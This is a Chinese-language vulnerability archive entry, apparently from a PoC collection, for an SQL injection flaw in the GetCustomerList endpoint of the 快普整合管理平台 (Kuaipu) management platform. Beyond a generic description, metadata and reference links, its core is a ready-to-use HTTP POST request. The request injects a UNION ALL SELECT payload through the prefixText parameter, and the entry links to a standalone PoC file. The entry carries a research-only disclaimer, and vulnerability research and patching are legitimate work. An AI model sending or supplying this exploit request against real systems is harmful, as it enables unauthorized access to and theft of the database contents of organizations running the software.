---
title: 快普整合管理平台 GetCustomerList SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 快普整合管理平台
published: '2025-08-06 11:12:55'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5207ffd7-44a7-4785-be3e-2958aa170553
biupoc_url: https://poc.biu.life/ti/lmVqyolxJCNe1xWFM-dC_tBRW1tAnfaQwjGjvSgrBqNCFX5zfib8IB2_3165qz6kHSQZZFmRdFjFFoqVRXU8TxjF5iynBTLoQaT6xWJqVphYcVU
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27112
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-19590
- https://blog.csdn.net/2401_84969310/article/details/138867409
- https://www.sxxdckj.com/cms/a/xia-men-kuai-pu-xin-xi-ji-shu-you-xian-gong-si-kuai-pu-M8-zheng-he-guan-li-ping-tai-cun-zai-SQL-zhu-ru-lou-dong.html
- https://www.ddpoc.com/DVB-2022-3820.html
---

# 快普整合管理平台 GetCustomerList SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lmVqyolxJCNe1xWFM-dC_tBRW1tAnfaQwjGjvSgrBqNCFX5zfib8IB2_3165qz6kHSQZZFmRdFjFFoqVRXU8TxjF5iynBTLoQaT6xWJqVphYcVU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：快普整合管理平台
- **收录日期**：2025-08-06 11:12:55
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /WebService/wsAutoComplete.asmx/GetCustomerList HTTP/1.1
Content-Type: application/x-www-form-urlencoded

prefixText=a'+UNION+ALL+SELECT+@@VERSION,NULL--&count=1&contextKey=a
```

独立文件：[`pocs/2025/2025_快普整合管理平台-getcustomerlist-sql注入漏洞.http`](../../pocs/2025/2025_快普整合管理平台-getcustomerlist-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/5207ffd7-44a7-4785-be3e-2958aa170553
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27112
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-19590
- https://blog.csdn.net/2401_84969310/article/details/138867409
- https://www.sxxdckj.com/cms/a/xia-men-kuai-pu-xin-xi-ji-shu-you-xian-gong-si-kuai-pu-M8-zheng-he-guan-li-ping-tai-cun-zai-SQL-zhu-ru-lou-dong.html
- https://www.ddpoc.com/DVB-2022-3820.html
